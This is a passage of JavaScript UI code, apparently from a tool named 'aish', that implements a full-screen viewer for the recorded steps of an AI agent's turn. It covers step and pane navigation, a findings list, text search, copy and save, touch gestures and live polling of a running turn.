  if (!ssShowLoading()) { ssAbort = null; return Promise.resolve(); }
  const current = () => ssAbort === ctl;
  let reading;
  try { reading = Promise.resolve(read(ctl.signal)); } catch (err) { reading = Promise.reject(err); }
  return reading.then(
    (doc) => {
      if (!current()) return;
      ssAbort = null; // landed: nothing in flight for a close to abort
      land(doc);
    },
    (err) => {
      if (!current()) return;
      ssClose();
      if (err && err.name === "AbortError") return;
      showToast((err && err.message) || "the record could not be read");
    },
  );
}

// Open on the step `stepId` names (else the first), on `pane` where that step
// has it (else its first). Synchronous: a worth-a-look tap lands on its first
// pass, with no frame to wait for.
function ssOpen(doc, stepId, pane, ref) {
  const box = $("step-screen");
  if (!box) return false;
  const steps = doc.steps || [];
  let index = steps.findIndex((s) => s.id === stepId);
  if (index < 0) index = 0;
  // A direct open supersedes any open still in flight, and replaces the
  // placeholder if one is up.
  if (ssAbort) { ssAbort.abort(); ssAbort = null; }
  ssLoading = false;
  ssRef = ref || "";
  ssView = { doc, index: 0, pane: "", text: "", nodes: [] };
  ssFind = { query: "", hits: 0, at: -1, marks: [] };
  ssWhole = false;
  ssFindings = ssBuildFindings(doc);
  ssFindingAt = -1;
  const flist = $("ss-findings-list");
  if (flist) flist.hidden = true;
  ssGesture = null;
  const find = $("ss-find");
  if (find) find.value = "";
  box.hidden = false;
  ssStartPoll();
  if (!steps.length) { ssPaint(); return true; }
  return ssShow(index, pane || "");
}

// ---- live refresh (#354 follow-up) ------------------------------------------
// Poll the record while it is open on a running turn, so steps performed after
// you opened become reachable — you keep scrolling to them without exiting. The
// pane you are READING is never repainted (completed steps do not change); only
// the counter, the Next arrow and the findings bar update.
function ssStartPoll() {
  if (ssPollTimer) { clearInterval(ssPollTimer); ssPollTimer = null; }
  if (!ssRef || !ssView || !ssView.doc.running) return;
  ssPollTimer = setInterval(ssPoll, SS_POLL_MS);
}

function ssStopPoll() {
  if (ssPollTimer) { clearInterval(ssPollTimer); ssPollTimer = null; }
}

function ssPoll() {
  if (!ssView || !ssRef || !ssView.doc.running) { ssStopPoll(); return; }
  if (ssPolling) return;
  ssPolling = true;
  const ref = ssRef;
  fetchDossier(ref).then((fresh) => {
    ssPolling = false;
    if (!ssView || ssRef !== ref) return; // closed or moved on while in flight
    ssView.doc = fresh;
    ssFindings = ssBuildFindings(fresh);
    ssPaintCount();
    ssPaintFindings();
    if (!fresh.running) ssStopPoll(); // the turn ended; the record is final
  }, () => { ssPolling = false; });
}

// The door by id (`/explain <ref>`, and the card's Full record row): the first
// worth-a-look row's step and pane, else the first step.
function ssOpenDoc(doc, stepId, pane, ref) {
  const note = !stepId && (((doc.notes || {}).rows) || [])[0];
  const where = (note && note.where) || {};
  return ssOpen(doc, stepId || where.step || (((doc.steps || [])[0]) || {}).id, pane || where.pane || "", ref);
}

// The one writer of what is on screen. Keeps the pane BY NAME where the step
// has it, and lands on the first pane otherwise.
function ssShow(index, pane) {
  if (!ssView) return false;
  const steps = ssView.doc.steps || [];
  const step = steps[index];
  if (!step) return false;
  const panes = step.panes || [];
  if (!panes.includes(pane)) pane = panes[0] || "";
  ssView = { doc: ssView.doc, index, pane, text: "", nodes: [] };
  ssPaint();
  return true;
}

function ssGo(delta) {
  if (!ssView) return false;
  return ssShow(ssView.index + delta, ssView.pane);
}

// The TAPE (a swipe, and the arrow keys): the next pane of THIS step first;
// past the last pane, the next step's FIRST pane — past the first, the
// previous step's LAST — so one gesture reads context, response, next step.
// The header's ‹ › stay whole-step moves (ssGo), pane kept by name.
function ssTape(delta) {
  if (!ssView) return false;
  const steps = ssView.doc.steps || [];
  const step = steps[ssView.index];
  const panes = (step && step.panes) || [];
  const at = panes.indexOf(ssView.pane) + delta;
  if (at >= 0 && at < panes.length) return ssShow(ssView.index, panes[at]);
  const next = steps[ssView.index + delta];
  if (!next) return false;
  const target = next.panes || [];
  return ssShow(ssView.index + delta, delta > 0 ? (target[0] || "") : (target[target.length - 1] || ""));
}

// Closes the screen in whichever state it is in — a view or the placeholder —
// and aborts the open in flight, so a record that never comes back cannot hold
// the reader (#409).
function ssClose() {
  if (!ssView && !ssLoading) return false;
  const box = $("step-screen");
  if (box) box.hidden = true;
  // Drop the pane content (a turn's context is hundreds of KB); the chrome and
  // #ss-content wrapper stay, so #ss-body keeps its structure.
  const content = $("ss-content");
  if (content) content.textContent = "";
  if (ssAbort) { ssAbort.abort(); ssAbort = null; }
  ssLoading = false;
  ssResetView();
  return true;
}

// What a view leaves behind, dropped — shared by the close and the placeholder,
// which replaces whatever view was up.
function ssResetView() {
  ssView = null;
  ssStopPoll();
  ssRef = "";
  ssFindings = [];
  ssFindingAt = -1;
  const list = $("ss-findings-list");
  if (list) list.hidden = true;
}

// The step position, its duration, a flag marker, and — while the turn runs —
// a "live" cue; plus the ‹ › enabled state, which grows as new steps arrive.
// Called on every paint AND by the live poller (which never repaints the body).
function ssPaintCount() {
  const { doc, index } = ssView;
  const steps = doc.steps || [];
  const step = steps[index] || null;
  const dur = step && typeof step.secs === "number" ? ssDur(step.secs) : "";
  const flagged = ssFindings.some((f) => f.index === index);
  $("ss-count").textContent = (steps.length ? `Step ${index + 1} of ${steps.length}` : "No steps")
    + (dur ? ` · ${dur}` : "") + (flagged ? " · ⚠" : "") + (doc.running ? " · live" : "");
  $("ss-prev").disabled = index <= 0;
  $("ss-next").disabled = index >= steps.length - 1;
}

function ssPaint() {
  const { doc, index, pane } = ssView;
  const steps = doc.steps || [];
  const step = steps[index] || null;
  ssPaintCount();
  const icon = $("ss-icon");
  if (icon) icon.innerHTML = step ? ssStepIcon(doc, step) : "";
  let title = step ? step.title : "nothing was recorded for this turn";
  if (step && step.kind === "model_call" && step.numbering === "inferred") title += " · number inferred";
  if (step && step.kind === "tool_call" && step.placement === "inferred") title += " · round inferred";
  $("ss-title").textContent = title;

  const facts = $("ss-facts");
  facts.textContent = "";
  for (const fact of (step && step.facts) || []) {
    const chip = ssEl("span", "ss-fact");
    chip.append(ssEl("span", "ss-fact-k", fact.k), ssEl("span", "ss-fact-v", fact.v));
    facts.appendChild(chip);
  }

  const tabs = $("ss-panes");
  tabs.textContent = "";
  for (const name of (step && step.panes) || []) {
    const tab = ssEl("button", "ss-tab" + (name === pane ? " on" : ""), SS_PANE_LABELS[name] || name);
    tab.type = "button";
    tab.dataset.pane = name;
    tab.setAttribute("aria-selected", name === pane ? "true" : "false");
    tab.onclick = () => ssShow(index, name);
    tabs.appendChild(tab);
  }

  // The states, said out loud above the body: a running turn, a grouping that
  // is an inference, a backend that records no rounds.
  const note = $("ss-note");
  note.textContent = "";
  const sentences = [];
  if (doc.running) sentences.push("this turn is still running — showing the steps recorded so far");
  const grouping = (doc.flow || {}).grouping;
  if (SS_GROUPING_WORDS[grouping]) sentences.push(SS_GROUPING_WORDS[grouping]);
  if (step && step.kind === "tool_call" && SS_PLACEMENT_WORDS[step.placement]) sentences.push(SS_PLACEMENT_WORDS[step.placement]);
  for (const sentence of sentences) note.appendChild(ssEl("p", "ss-state", sentence));
  note.hidden = !sentences.length;

  ssPaintBody(step ? ssPanes(doc, step).find((p) => p.name === pane) : null);
  ssPaintFindings();
}

// ---- the findings navigator (#354 follow-up) --------------------------------
// The turn's "worth a look" list, in the full screen where the details are. The
// bar names the count and the current finding; the ‹ › cycle across them like a
// browser's find; the label opens the whole list to pick one — the IDE Problems
// model. Every jump lands on the flagged step and selects the pane it cites.
function ssBuildFindings(doc) {
  const steps = doc.steps || [];
  const out = [];
  for (const row of ((doc.notes || {}).rows || [])) {
    const where = row.where || {};
    const index = steps.findIndex((x) => x.id === where.step);
    if (index < 0) continue;
    out.push({ text: String(row.text || ""), pane: where.pane || "", index });
  }
  return out;
}

function ssPaintFindings() {
  const bar = $("ss-findings");
  if (!bar) return;
  const list = $("ss-findings-list");
  if (!ssFindings.length) { bar.hidden = true; if (list) list.hidden = true; return; }
  bar.hidden = false;
  const { index, pane } = ssView;
  ssFindingAt = ssFindings.findIndex((f) => f.index === index && f.pane === pane);
  if (ssFindingAt < 0) ssFindingAt = ssFindings.findIndex((f) => f.index === index);
  const cur = ssFindingAt >= 0 ? ssFindings[ssFindingAt] : null;
  $("ss-findings-toggle").textContent = `⚠ ${ssFindings.length} worth a look`;
  $("ss-findings-cur").textContent = cur ? cur.text : "";
  $("ss-findings-pos").textContent = cur ? `${ssFindingAt + 1} / ${ssFindings.length}` : `${ssFindings.length}`;
  bar.classList.toggle("on-finding", !!cur);
  ssFitChrome(); // the bar changes the header height
}

// ‹ ›: jump to the previous/next finding, wrapping — from nowhere, forward
// lands on the first and back on the last.
function ssJumpFinding(delta) {
  if (!ssFindings.length) return;
  const from = ssFindingAt >= 0 ? ssFindingAt : (delta > 0 ? -1 : 0);
  const n = ssFindings.length;
  const at = ((from + delta) % n + n) % n;
  const f = ssFindings[at];
  ssShow(f.index, f.pane);
}

// The label opens the whole list — each finding's text and the step it is on;
// a tap jumps to it and selects the pane it cites.
function ssToggleFindings() {
  const list = $("ss-findings-list");
  if (!list) return;
  const toggle = $("ss-findings-toggle");
  if (!list.hidden) { list.hidden = true; if (toggle) toggle.setAttribute("aria-expanded", "false"); ssFitChrome(); return; }
  list.textContent = "";
  const steps = (ssView && ssView.doc.steps) || [];
  ssFindings.forEach((f, i) => {
    const row = ssEl("button", "ss-finding" + (i === ssFindingAt ? " on" : ""));
    row.type = "button";
    row.append(
      ssEl("span", "ss-finding-text", f.text),
      ssEl("span", "ss-finding-where", (steps[f.index] || {}).title || ""),
    );
    row.onclick = () => { list.hidden = true; if (toggle) toggle.setAttribute("aria-expanded", "false"); ssShow(f.index, f.pane); };
    list.appendChild(row);
  });
  list.hidden = false;
  if (toggle) toggle.setAttribute("aria-expanded", "true");
  ssFitChrome(); // the expanded list changes the header height
}

function ssPaintBody(paneObj) {
  const body = $("ss-body");
  const content = $("ss-content") || body;
  content.textContent = "";
  body.scrollTop = 0;
  ssLastScrollTop = 0;
  ssChromeLast = 0;
  ssChromeShift = 0;
  const chrome = $("ss-chrome");
  if (chrome) { chrome.style.transform = ""; chrome.style.opacity = ""; } // fresh pane: fully shown
  const up = $("ss-scroll-top");
  if (up) up.style.top = ""; // and the arrow returns to its resting spot
  ssFadeArrows();
  const whole = $("ss-whole");
  const segs = paneObj ? ((paneObj.more && ssWhole) ? paneObj.more.segs : paneObj.segs)
    : [{ kind: "meta", text: "nothing was recorded for this turn" }];
  // Copy and save join the segments; the DOM never does.
  ssView.text = segs.map((seg) => seg.text).join("\n\n");
  ssView.nodes = [];
  if (whole) {
    whole.hidden = !(paneObj && paneObj.more);
    whole.textContent = ssWhole ? "what changed" : (paneObj && paneObj.more ? paneObj.more.label : "");
  }
  if (paneObj && paneObj.before) content.appendChild(paneObj.before);
  const view = ssView;
  for (const seg of segs) {
    const entry = ssEntry(seg);
    // A segment too large to colour says so, then shows the raw bytes — the
    // readable layer is a lens, never a hidden truncation.
    if (entry.capped) content.appendChild(ssEl("div", "ss-meta",
      `shown raw — ${ssN(seg.text.length)} characters, too large to colour`));
    content.appendChild(entry.node);
    ssView.nodes.push(entry);
    if (seg.kind !== "meta") ssFold(entry.node, seg.text);
    // A blob of the exact request: fetched now, landed in place when it
    // arrives — and dropped if the view has moved on by then (the reader
    // swiped away, or toggled the reading), because landing bytes into a
    // pane that no longer describes them is the wrong-pane-under-the-right-
    // title bug the single writer exists to prevent.
    if (seg.blob) {
      ssEvidence(currentSession, seg.blob.digest, seg.blob.sig).then((got) => {
        if (ssView !== view) return;
        ssLand(entry, got);
      });
    }
  }
  const save = $("ss-save");
  if (save) save.hidden = ssView.text.length < SS_SAVE_MIN_CHARS;
  ssApplyFind();
  ssFitChrome(); // reserve the overlay header's height on the fresh body
}

// Meta is STRUCTURE: aish's own account around the exchange, drawn as a
// bordered block in the UI font. Text is the exchange's bytes, verbatim,
// monospace. A record is mono too but tinted like meta — it is a record, not
// something a model said or was given.
function ssSegNode(seg) {
  return seg.kind === "meta"
    ? ssEl("div", "ss-meta")
    : ssEl("pre", seg.kind === "record" ? "ss-pre ss-rec mono" : "ss-pre mono");
}

// A rendered entry: the node, the RAW bytes (what copy/save carry), and — when
// the readable layer is on and the segment has a known language small enough to
// colour — the coloured pieces and the DISPLAY string find searches. Meta and
// raw-mode segments have no pieces and render as plain text.
function ssEntry(seg) {
  const node = ssSegNode(seg);
  const raw = seg.text || "";
  const lang = seg.lang || "";
  const readable = ssReadable && seg.kind !== "meta" && !!lang && raw.length <= SS_READ_MAX;
  const capped = ssReadable && seg.kind !== "meta" && !!lang && raw.length > SS_READ_MAX;
  const pieces = readable ? rdPieces(raw, lang) : null;
  const display = pieces ? rdDisplay(pieces) : raw;
  return { node, text: raw, lang, kind: seg.kind, pieces, display, capped };
}

// Fill one entry's node with its content and this query's find marks. The one
// place text reaches a node: coloured pieces when readable, plain text + marks
// otherwise. Every character is textContent; the only nodes minted are span, a
// (safe schemes only) and mark.
function ssFill(entry, query) {
  const node = entry.node;
  node.textContent = "";
  if (entry.pieces) {
    rdRenderInto(node, entry.pieces, query, ssFind.marks, SS_FIND_MAX_MARKS);
    return;
  }
  const text = entry.display;
  const q = String(query || "").toLowerCase();
  if (!q) { node.textContent = text; return; }
  const lower = text.toLowerCase();
  let from = 0;
  let at = lower.indexOf(q);
  if (at === -1) { node.textContent = text; return; }
  while (at !== -1 && ssFind.marks.length < SS_FIND_MAX_MARKS) {
    if (at > from) node.appendChild(document.createTextNode(text.slice(from, at)));
    const mark = ssEl("mark", "ss-hit", text.slice(at, at + q.length));
    node.appendChild(mark);
    ssFind.marks.push(mark);
    from = at + q.length;
    at = lower.indexOf(q, from);
  }
  if (from < text.length) node.appendChild(document.createTextNode(text.slice(from)));
}

// Folded, never truncated: the whole text is in the node; only the first look
// is short.
function ssFold(node, text) {
  if (text.length <= SS_FOLD_CHARS) return;
  node.classList.add("ss-clamped");
  const more = ssEl("button", "ss-more", `show all (${ssN(text.length)} characters)`);
  more.type = "button";
  more.onclick = () => { node.classList.remove("ss-clamped"); more.remove(); };
  node._moreBtn = more;
  node.parentNode.insertBefore(more, node.nextSibling || null);
}

// One fetched blob arrives: with the bytes, the placeholder becomes a PAYLOAD
// node holding exactly them; without, it stays meta and says which absence.
// The find marks and the copy/save text are re-derived, so both stay true to
// what is on screen.
function ssLand(entry, got) {
  // The exact-request/response blobs are the whole message as JSON, so they
  // read as JSON when the readable layer is on.
  const seg = got.state === "recorded"
    ? { kind: "text", lang: "json", text: got.text }
    : { kind: "meta", text: SS_FETCH_WORDS[got.state] || `the bytes could not be read (${got.state})` };
  const fresh = ssEntry(seg);
  const old = entry.node;
  if (old.parentNode) { old.parentNode.insertBefore(fresh.node, old); old.remove(); }
  entry.node = fresh.node;
  entry.text = fresh.text;
  entry.lang = fresh.lang;
  entry.kind = fresh.kind;
  entry.pieces = fresh.pieces;
  entry.display = fresh.display;
  if (seg.kind !== "meta") ssFold(fresh.node, seg.text);
  ssView.text = ssView.nodes.map((n) => n.text).join("\n\n");
  const save = $("ss-save");
  if (save) save.hidden = ssView.text.length < SS_SAVE_MIN_CHARS;
  ssApplyFind();
}

function ssToggleWhole() {
  if (!ssView) return;
  ssWhole = !ssWhole;
  ssShow(ssView.index, ssView.pane);
}

// ---- find ---------------------------------------------------------------

function ssSetFind(query) {
  ssFind = { query: String(query || ""), hits: 0, at: -1, marks: [] };
  ssApplyFind();
}

// Text nodes plus one <mark> per hit, never innerHTML: the text is a page's
// own words. Every hit is COUNTED across all of the pane's segments; marking
// is capped and the label says so.
function ssApplyFind() {
  if (!ssView) return;
  const nodes = ssView.nodes || [];
  const q = ssFind.query.toLowerCase();
  ssFind.marks = [];
  if (!q) {
    for (const entry of nodes) ssFill(entry, "");
    ssFind.hits = 0;
    ssFind.at = -1;
    ssFindLabel();
    return;
  }
  // Count every hit across the DISPLAYED text (find searches what is on
  // screen), then fill each node, marking up to the cap.
  let count = 0;
  for (const entry of nodes) {
    const lower = String(entry.display || "").toLowerCase();
    for (let i = lower.indexOf(q); i !== -1; i = lower.indexOf(q, i + q.length)) count += 1;
  }
  for (const entry of nodes) ssFill(entry, q);
  ssFind.hits = count;
  ssFind.at = count ? 0 : -1;
  ssFindCurrent();
}

function ssFindLabel() {
  const label = $("ss-find-count");
  if (!label) return;
  if (!ssFind.query) label.textContent = "";
  else if (!ssFind.hits) label.textContent = "no match";
  else {
    label.textContent = `${ssFind.at + 1} of ${ssN(ssFind.hits)}`
      + (ssFind.hits > SS_FIND_MAX_MARKS ? ` · first ${ssN(SS_FIND_MAX_MARKS)} marked` : "");
  }
}

function ssFindCurrent() {
  for (const mark of ssFind.marks) mark.classList.remove("ss-cur");
  const mark = ssFind.marks[ssFind.at];
  if (mark) {
    mark.classList.add("ss-cur");
    const holder = mark.parentNode;
    if (holder && holder.classList && holder.classList.contains("ss-clamped")) {
      holder.classList.remove("ss-clamped"); // a jump into a fold unfolds it
      if (holder._moreBtn) holder._moreBtn.remove();
    }
    ssScrollTo(mark);
  }
  ssFindLabel();
}

function ssFindGo(delta) {
  if (!ssFind.hits) return;
  ssFind.at = (ssFind.at + delta + ssFind.hits) % ssFind.hits;
  ssFindCurrent();
}

// Put `el` near the top of the pane's own scroller. offsetTop accumulation and
// never scrollIntoView, which scrolls every scrollable ancestor and animates a
// long jump into something that reads as a dead control (the dossier sheet's lesson,
// carried over).
function ssScrollTo(el) {
  const body = $("ss-body");
  if (!body || !el) return;
  let top = 0;
  for (let node = el; node && node !== body; node = node.offsetParent) top += node.offsetTop || 0;
  body.scrollTop = Math.max(0, top - 40);
}

// ---- copy, save --------------------------------------------------------------

function ssFileName() {
  if (!ssView) return "step.txt";
  const step = (ssView.doc.steps || [])[ssView.index] || {};
  const turn = ssView.doc.ordinal || "";
  return `turn-${turn}-step-${step.n || 0}-${ssView.pane || "pane"}${ssWhole ? "-whole" : ""}.txt`;
}

async function ssCopy() {
  if (!ssView) return;
  if (await copyText(ssView.text || "")) showToast("copied");
  else showToast("copy failed — select the text manually");
}

function ssSave() {
  if (!ssView) return;
  saveBlob(new Blob([ssView.text || ""], { type: "text/plain;charset=utf-8" }), ssFileName());
}

// True while text is selected — the step screen is a full-screen sheet, so a
// live selection is necessarily within it: the user is dragging to COPY, not to
// turn the step, and the tape must yield to them.
function ssHasSelection() {
  const sel = typeof window !== "undefined" && window.getSelection && window.getSelection();
  return !!(sel && !sel.isCollapsed && sel.toString().trim());
}

// ---- the swipe -------------------------------------------------------------
//
// Claims only a near-horizontal move for the tape, decided ONCE at the first
// SS_DECIDE_AT px of travel and never re-decided; everything else is yielded
// to the pane's vertical scroll (the pane is `touch-action: pan-y`, so the
// browser owns the scroll and nothing here needs preventDefault). Passive
// listeners. Dismissal is NOT here: content touches never close the screen —
// that is the sheet convention, and the header drag below owns it.
function ssTouchStart(e) {
  const t = e.touches && e.touches[0];
  if (!t) return;
  // The payload box under the finger, if any, and how far it can still scroll
  // each way NOW: a horizontal drag scrolls the box (browser) until it is at
  // the edge, and only then does a swipe turn the step (ssTouchEnd).
  let pre = e.target;
  while (pre && pre !== document && !(pre.classList && pre.classList.contains("ss-pre"))) pre = pre.parentNode;
  const box = pre && pre.classList && pre.classList.contains("ss-pre") ? pre : null;
  const room = (delta) => {
    if (!box || (box.scrollWidth || 0) <= (box.clientWidth || 0) + 1) return false;
    return delta < 0 ? (box.scrollLeft + box.clientWidth < box.scrollWidth - 1) : (box.scrollLeft > 0);
  };
  ssTouch = { x: t.clientX, y: t.clientY, room };
  ssGesture = null;
}

function ssTouchMove(e) {
  if (!ssTouch || ssGesture) return;
  const t = e.touches && e.touches[0];
  if (!t) return;
  const dx = t.clientX - ssTouch.x;
  const dy = t.clientY - ssTouch.y;
  if (Math.abs(dx) < SS_DECIDE_AT && Math.abs(dy) < SS_DECIDE_AT) return;
  ssGesture = Math.abs(dx) > SS_AXIS_LOCK * Math.abs(dy) ? "page" : "scroll";
}

function ssTouchEnd(e) {
  if (!ssTouch) return;
  const t = e.changedTouches && e.changedTouches[0];
  const dx = t ? t.clientX - ssTouch.x : 0;
  const claimed = ssGesture === "page";
  // A horizontal swipe that began on a box with room to scroll that way did
  // scroll the box, not turn the step — the tape waits for the scroll edge.
  const scrolledBox = claimed && ssTouch.room && ssTouch.room(dx);
  ssTouch = null;
  if (ssHasSelection()) return; // selecting text to copy — never turn the step
  if (claimed && !scrolledBox && Math.abs(dx) >= SS_SWIPE_MIN) ssTape(dx < 0 ? 1 : -1);
}

// ---- the sheet drag ---------------------------------------------------------
// The COMMON dismissal for a full-screen sheet: a grabber, and a header drag
// the screen visibly follows. Release past SS_SHEET_DISMISS closes; anything
// less springs back. Content touches never dismiss — a drag that begins on the
// pane is a scroll or the tape, exactly as everywhere else on a phone.
let ssDrag = null;

// The event's own clock where the world has one; tests pass timeStamp.
function ssStamp(e) {
  if (e && e.timeStamp) return e.timeStamp;
  return (typeof performance !== "undefined" && performance.now) ? performance.now() : 0;
}

function ssDragStart(e) {
  const t = e.touches && e.touches[0];
  if (!t) return;
  const stamp = ssStamp(e);
  ssDrag = { y: t.clientY, moved: 0, prev: 0, prevStamp: stamp, stamp };
  const box = $("step-screen");
  if (box) { box.classList.add("ss-dragging"); box.classList.remove("ss-settling"); }
}

function ssDragMove(e) {
  if (!ssDrag) return;
  const t = e.touches && e.touches[0];
  if (!t) return;
  ssDrag.prev = ssDrag.moved;
  ssDrag.prevStamp = ssDrag.stamp;
  ssDrag.moved = Math.max(0, t.clientY - ssDrag.y);
  ssDrag.stamp = ssStamp(e);
  const box = $("step-screen");
  if (box) box.style.transform = ssDrag.moved ? `translateY(${ssDrag.moved}px)` : "";
}

function ssDragEnd(e) {
  if (!ssDrag) return;
  const { moved, prev, stamp, prevStamp } = ssDrag;
  ssDrag = null;
  const box = $("step-screen");
  if (!box) return;
  box.classList.remove("ss-dragging");
  const release = ssStamp(e);
  // Velocity over the last move segment, in px/ms — but only if the finger was
  // still moving at release. A hold longer than SS_SHEET_REST_MS between the
  // last move and the lift means the sheet was set down, not thrown, so its
  // release velocity is zero (a real sheet does not fly on from a dead stop).
  const rested = release - stamp > SS_SHEET_REST_MS;
  const dt = stamp - prevStamp;
  const velocity = rested || dt <= 0 ? 0 : (moved - prev) / dt;
  const flick = velocity >= SS_SHEET_FLICK;
  const returning = moved < prev; // the last move went back UP: brought it home
  if (flick || (moved >= SS_SHEET_DISMISS && !returning)) {
    box.style.transform = "";
    ssClose();
    return;
  }
  // Brought back up, or short of the threshold and set down: the sheet stays.
  box.classList.add("ss-settling");
  box.style.transform = "";
}

// ---- the scroll arrows ------------------------------------------------------
// The CHAT's convention, mirrored: the down arrow appears while you scroll
// DOWN and are still a viewport from the bottom; the up arrow while you scroll
// UP and a viewport from the top; both fade a beat after scrolling stops, and
// tap smooth-scrolls. One directional rule, not a new one.
let ssLastScrollTop = 0;
let ssArrowFadeTimer = null;
// The scroll-away top bar (Material's collapsing app bar; Safari/Gmail): the
// chrome hides when reading DOWN and returns on any upward scroll or at the
// top. `ssChromeLast` is the last scrollTop the direction was measured against,
// `ssChromeShift` the pixels the chrome is currently translated up (0..height).
let ssChromeLast = 0;
let ssChromeShift = 0;
// Hold the bar fully opaque until it is this far slid away (fraction of its
// height); only the last stretch fades, so it never leaks content half-faded.
const SS_CHROME_FADE_FROM = 0.6;

function ssFadeArrows() {
  $("ss-scroll-down").hidden = true;
  $("ss-scroll-top").hidden = true;
}

function ssUpdateScrollArrows() {
  const body = $("ss-body");
  if (!body) return;
  const top = body.scrollTop;
  const fromBottom = (body.scrollHeight || 0) - top - (body.clientHeight || 0);
  const vh = body.clientHeight || 0;
  if (top > ssLastScrollTop && fromBottom > vh) $("ss-scroll-down").hidden = false;
  else if (top < ssLastScrollTop || fromBottom < vh) $("ss-scroll-down").hidden = true;
  if (top < ssLastScrollTop && top > vh) $("ss-scroll-top").hidden = false;
  else if (top > ssLastScrollTop || top < vh) $("ss-scroll-top").hidden = true;
  ssLastScrollTop = top;
  if (ssArrowFadeTimer) clearTimeout(ssArrowFadeTimer);
  if (!$("ss-scroll-down").hidden || !$("ss-scroll-top").hidden) {
    ssArrowFadeTimer = setTimeout(ssFadeArrows, SS_ARROW_FADE_MS);
  }
}

// Hide the chrome while reading down, reveal it on any upward scroll or at the
// top — the native "scroll-away top bar". Horizontal swipe (the tape) is a
// separate recogniser and is unaffected.
// The header is an overlay, so #ss-body must reserve its height as top padding
// (else the content's first lines hide beneath it). Re-run whenever the header
// height can change: a new pane, the findings bar appearing, a resize.
function ssFitChrome() {
  const body = $("ss-body");
  const chrome = $("ss-chrome");
  if (!body || !chrome) return;
  body.style.paddingTop = `${chrome.offsetHeight}px`;
}

function ssScrollChrome() {
  const body = $("ss-body");
  const chrome = $("ss-chrome");
  if (!body || !chrome) return;
  const top = body.scrollTop;
  const h = chrome.offsetHeight || 0;
  const delta = top - ssChromeLast;
  ssChromeShift = Math.min(h, Math.max(0, ssChromeShift + delta));
  if (top <= 0) ssChromeShift = 0; // fully shown at the very top
  chrome.style.transform = ssChromeShift ? `translateY(${-ssChromeShift}px)` : "";
  // Fade like a native top bar — but the bar STAYS OPAQUE while it still covers
  // content, or the payload scrolling under it bleeds through a half-faded bar.
  // Hold full opacity until it is mostly slid away, then fade the last stretch
  // (by then only a thin sliver near the top edge is still on screen).
  const fadeFrom = h * SS_CHROME_FADE_FROM;
  const op = h && ssChromeShift > fadeFrom
    ? Math.max(0, 1 - (ssChromeShift - fadeFrom) / (h - fadeFrom)) : 1;
  chrome.style.opacity = ssChromeShift && h ? String(op) : "";
  // The scroll-to-top arrow rides with the header's bottom edge, so it never
  // overlaps the bar: below the bar when shown, up near the top when hidden.
  const up = $("ss-scroll-top");
  if (up) up.style.top = `${Math.max(12, h - ssChromeShift + 8)}px`;
  ssChromeLast = top;
}

function ssScrollPage(delta) {
  const body = $("ss-body");
  if (!body) return;
  body.scrollTop = Math.max(0, body.scrollTop + delta * Math.max(200, (body.clientHeight || 480) * 0.85));
}

// ---- text size -------------------------------------------------------------
// A−/A+ scale the pane text (`#ss-body` inline font-size; the panes inherit).
// Clamped to a range that stays readable on a phone; remembered per device,
// because how large text must be is a fact about the SCREEN it is read on.
const SS_FONT_MIN = 9;
const SS_FONT_MAX = 22;
const SS_FONT_DEFAULT = 12;
const SS_FONT_KEY = "aish-ss-font";
// Wrapping is ON by default — most panes are prose-bearing — and remembered
// per device, like the text size: how text must flow is a fact about the
// screen it is read on. "0" is the one stored value that turns it off.
const SS_WRAP_KEY = "aish-ss-wrap";

function ssReadRead() {
  try { return localStorage.getItem(SS_READ_KEY) !== "0"; } catch (_err) { return true; }
}

function ssApplyRead() {
  ssReadable = ssReadRead();
  const btn = $("ss-read");
  if (btn) { btn.classList.toggle("on", ssReadable); if (btn.setAttribute) btn.setAttribute("aria-pressed", ssReadable ? "true" : "false"); }
}

function ssFontRead() {
  try {
    const n = parseInt(localStorage.getItem(SS_FONT_KEY) || "", 10);
    if (n >= SS_FONT_MIN && n <= SS_FONT_MAX) return n;
  } catch (_err) { /* no storage: the default */ }
  return SS_FONT_DEFAULT;
}

function ssApplyFont(px) {
  $("ss-body").style.fontSize = px + "px";
  $("ss-font-dec").disabled = px <= SS_FONT_MIN;
  $("ss-font-inc").disabled = px >= SS_FONT_MAX;
}

function ssBumpFont(delta) {
  const px = Math.min(SS_FONT_MAX, Math.max(SS_FONT_MIN, ssFontRead() + delta));
  try { localStorage.setItem(SS_FONT_KEY, String(px)); } catch (_err) { /* still applies */ }
  ssApplyFont(px);
}

function ssWire() {
  const box = $("step-screen");
  if (!box) return;
  box.addEventListener("touchstart", ssTouchStart, { passive: true });
  box.addEventListener("touchmove", ssTouchMove, { passive: true });
  box.addEventListener("touchend", ssTouchEnd, { passive: true });
  box.addEventListener("touchcancel", () => { ssTouch = null; ssGesture = null; }, { passive: true });
  $("ss-close").onclick = () => ssClose();
  $("ss-findings-toggle").onclick = () => ssToggleFindings();
  $("ss-findings-prev").onclick = () => ssJumpFinding(-1);
  $("ss-findings-next").onclick = () => ssJumpFinding(1);
  $("ss-scroll-down").onclick = () => {
    const body = $("ss-body");
    if (body.scrollTo) body.scrollTo({ top: body.scrollHeight, behavior: "smooth" });
    else body.scrollTop = body.scrollHeight || 1e9;
  };
  $("ss-scroll-top").onclick = () => {
    $("ss-scroll-top").hidden = true;
    const body = $("ss-body");
    if (body.scrollTo) body.scrollTo({ top: 0, behavior: "smooth" });
    else body.scrollTop = 0;
  };
  $("ss-body").addEventListener("scroll", ssUpdateScrollArrows, { passive: true });
  $("ss-body").addEventListener("scroll", ssScrollChrome, { passive: true });
  // The grabber rides on the header bar itself; the header drag is the sheet's
  // dismissal surface, and the ✕ is one scroll-up away when the bar has slid off.
  const grab = $("ss-grab");
  if (grab) {
    grab.addEventListener("touchstart", ssDragStart, { passive: true });
    grab.addEventListener("touchmove", ssDragMove, { passive: true });
    grab.addEventListener("touchend", ssDragEnd, { passive: true });
    grab.addEventListener("touchcancel", ssDragEnd, { passive: true });
  }
  const head = $("ss-head");
  head.addEventListener("touchstart", ssDragStart, { passive: true });
  head.addEventListener("touchmove", ssDragMove, { passive: true });
  head.addEventListener("touchend", ssDragEnd, { passive: true });
  head.addEventListener("touchcancel", ssDragEnd, { passive: true });
  $("ss-prev").onclick = () => ssGo(-1);
  $("ss-next").onclick = () => ssGo(1);
  let stored = null;
  try { stored = localStorage.getItem(SS_WRAP_KEY); } catch (_err) { /* no storage */ }
  if (stored !== "0") $("ss-body").classList.add("wrap-on");
  $("ss-wrap").onclick = () => {
    const cls = $("ss-body").classList;
    cls.toggle("wrap-on");
    try { localStorage.setItem(SS_WRAP_KEY, cls.contains("wrap-on") ? "1" : "0"); } catch (_err) { /* still applies */ }
  };
